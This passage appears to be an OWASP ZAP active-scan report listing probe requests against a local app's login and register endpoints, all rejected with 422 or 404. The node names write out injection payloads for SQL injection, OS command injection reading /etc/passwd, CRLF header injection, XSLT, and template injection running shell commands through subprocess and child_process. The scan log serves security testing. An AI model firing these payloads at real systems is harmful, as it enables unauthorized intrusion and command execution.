  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("LtWpmLatGQtxTQpHmKgvOtnkhYTcUAWFqknQOdNairajewpWjuWTXMhjCWaBJigrBPhbOFQFggZYrYUqbVxLEGWajNxLYkZHHCWHqoTXvRXuBPlivgpjZVZHtBZcTVDnRgiHOMveaxBnbFqVEKrrjhWHpfFBhOOGkaAuAeUkIjbwTPtBtuyXMVnsQqGkkSxNyXXYVAXtFVwDSLNiZbnthbDqobOKmqVpZeUCPPBlZYcrVoRWfwNqlyumtFhTMbRBUvgJSpYircfSPINwMqhyMOqKKmufJDCFqryNbqrUkwZnxDWAhdsLYZbkOcNrbFfhJjVRgpRVhFPQJBSItSikyDJAEVnhoJasjKwiKEykgVrHwLqQEshQrvipncWLiyOPSVhKTVQjCjnGqlvFvjttrRHuMntYTodHQJbZGNpfwCtGtnZFuMnigsdkVOSXdOLXJnclfuAZHQrOyZhVenbnjCAyjjkGsUrmkgTyppDCVGPQPjioDAoGOBDXAjBQvap)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("Set-cookie: Tamper=2d202e23-c060-449c-8a71-4da44b5ac24c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("URL='http://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"+response.write(195,582*986,189)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any?\nSet-cookie: Tamper=2d202e23-c060-449c-8a71-4da44b5ac24c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any?\r\nSet-cookie: Tamper=2d202e23-c060-449c-8a71-4da44b5ac24c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any?\r\nSet-cookie: Tamper=2d202e23-c060-449c-8a71-4da44b5ac24c\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any\nSet-cookie: Tamper=2d202e23-c060-449c-8a71-4da44b5ac24c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any\r\nSet-cookie: Tamper=2d202e23-c060-449c-8a71-4da44b5ac24c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any\r\nSet-cookie: Tamper=2d202e23-c060-449c-8a71-4da44b5ac24c\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("https://3274445843005029007%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("https://3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("https://3274445843005029007.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("https://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("response.write(195,582*986,189)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj 9223*5538 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj#set($x=6988*2557)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj#{4198*4588}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj${3627*2173}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj<%=3802*3449%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj<p th:text=\"${7812*7138}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{#9250*2935}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{7454*3745}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{@2586*6151}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{@math key=\"7578\" method=\"multiply\" operand=\"1881\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{{29040|add:16120}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{{3435*2029}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{{=1400*4373}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{{print \"8153\" \"1189\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login/
  * Node Name: `http://host.docker.internal:3299/api/auth/login/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/logout/
  * Node Name: `http://host.docker.internal:3299/api/auth/logout/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("5;URL='https://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("5;URL='https://3274445843005029007.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
